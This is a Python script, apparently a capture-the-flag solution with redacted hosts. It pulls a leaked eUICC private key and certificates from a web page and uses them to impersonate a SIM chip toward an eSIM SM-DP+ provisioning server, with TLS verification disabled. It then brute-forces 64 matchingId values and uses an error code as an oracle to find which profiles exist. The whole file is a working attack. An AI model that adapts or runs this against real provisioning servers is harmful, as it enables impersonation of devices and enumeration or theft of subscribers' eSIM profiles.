import os, re, json, base64, sys, urllib.request, ssl
from cryptography import x509
from cryptography.hazmat.primitives.serialization import Encoding
import pySim.esim.rsp as rsp
from pySim.esim import es9p
from pySim.esim.x509_cert import CertAndPrivkey

# Challenge infrastructure redacted for the public writeup.
SMDP_HOST="dpp.REDACTED"          # SM-DP+ hostname from the LPA activation code
PAGE_URL="http://REDACTED/"       # challenge web page hosting the hidden eUICC identity
URL="https://%s/" % SMDP_HOST
peer=es9p.Es9pApiClient(URL, server_cert_verify=False)

def refresh():
    import requests; requests.packages.urllib3.disable_warnings()
    html=requests.get(PAGE_URL,timeout=10).text
    for b64 in re.findall(r'test-euicc : ([A-Za-z0-9+/=]+)', html):
        try:
            j=json.loads(base64.b64decode(b64))
            os.makedirs('rc',exist_ok=True)
            open('rc/SK.pem','w').write(j['key_pem'])
            open('rc/EUICC.der','wb').write(base64.b64decode(j['cert_euicc_der_b64']))
            open('rc/EUM.der','wb').write(base64.b64decode(j['cert_eum_der_b64']))
            open('rc/CI.der','wb').write(base64.b64decode(j['cert_ci_der_b64']))
            return True
        except: pass
    return False

def load():
    ck=CertAndPrivkey(); ck.cert_from_der_file("rc/EUICC.der"); ck.privkey_from_pem_file("rc/SK.pem")
    eum=x509.load_der_x509_certificate(open("rc/EUM.der","rb").read())
    ci=x509.load_der_x509_certificate(open("rc/CI.der","rb").read())
    pk=[e.value.key_identifier for e in ci.extensions if isinstance(e.value,x509.SubjectKeyIdentifier)][0]
    return ck,eum,pk

def probe(mid,ck,eum,pk):
    ei={'svn':b'\x02\x04\x00','euiccCiPKIdListForVerification':[pk],'euiccCiPKIdListForSigning':[pk]}
    d={'euiccChallenge':os.urandom(16),'euiccInfo1':ei,'smdpAddress':SMDP_HOST}
    r=peer.call_initiateAuthentication(d)   # raises on stale
    ss1=r['serverSigned1']
    ei2={'profileVersion':b'\x02\x03\x01','svn':b'\x02\x04\x00','euiccFirmwareVer':b'\x23\x42\x00','extCardResource':b'\x81\x01\x00\x82\x04\x00\x04\x9ch\x83\x02"#','uiccCapability':(b'k6\xd3\xc3',32),'javacardVersion':b'\x11\x02\x00','globalplatformVersion':b'\x02\x03\x00','rspCapability':(b'\x9c',6),'euiccCiPKIdListForVerification':[pk],'euiccCiPKIdListForSigning':[pk],'ppVersion':b'\x01\x00\x00','sasAcreditationNumber':'X'}
    es1={'transactionId':bytes.fromhex(r['transactionId']),'serverAddress':ss1['serverAddress'],'serverChallenge':ss1['serverChallenge'],'euiccInfo2':ei2,'ctxParams1':('ctxParamsForCommonAuthentication',{'matchingId':mid,'deviceInfo':{'tac':b'\x35\x23\x01\x45','deviceCapabilities':{}}})}
    sig=ck.ecdsa_sign(rsp.asn1.encode('EuiccSigned1',es1))
    req={'transactionId':r['transactionId'],'authenticateServerResponse':('authenticateResponseOk',{'euiccSigned1':es1,'euiccSignature1':sig,'euiccCertificate':rsp.asn1.decode('Certificate',ck.get_cert_as_der()),'eumCertificate':rsp.asn1.decode('Certificate',eum.public_bytes(Encoding.DER))})}
    try:
        peer.call_authenticateClient(req); return True
    except Exception as e:
        if '8.2.6' in str(e): return False
        raise

refresh(); ck,eum,pk=load()
found=[]
cands=[f"RPROFILE{i:04d}" for i in range(0,64)]
i=0
while i < len(cands):
    mid=cands[i]
    try:
        ok=probe(mid,ck,eum,pk)
        if ok: found.append(mid); print("EXISTS",mid,flush=True)
        i+=1
    except Exception as e:
        # likely stale PKI -> refresh
        if refresh(): ck,eum,pk=load()
        else: print("refresh failed",e); break
print("FOUND:",found)
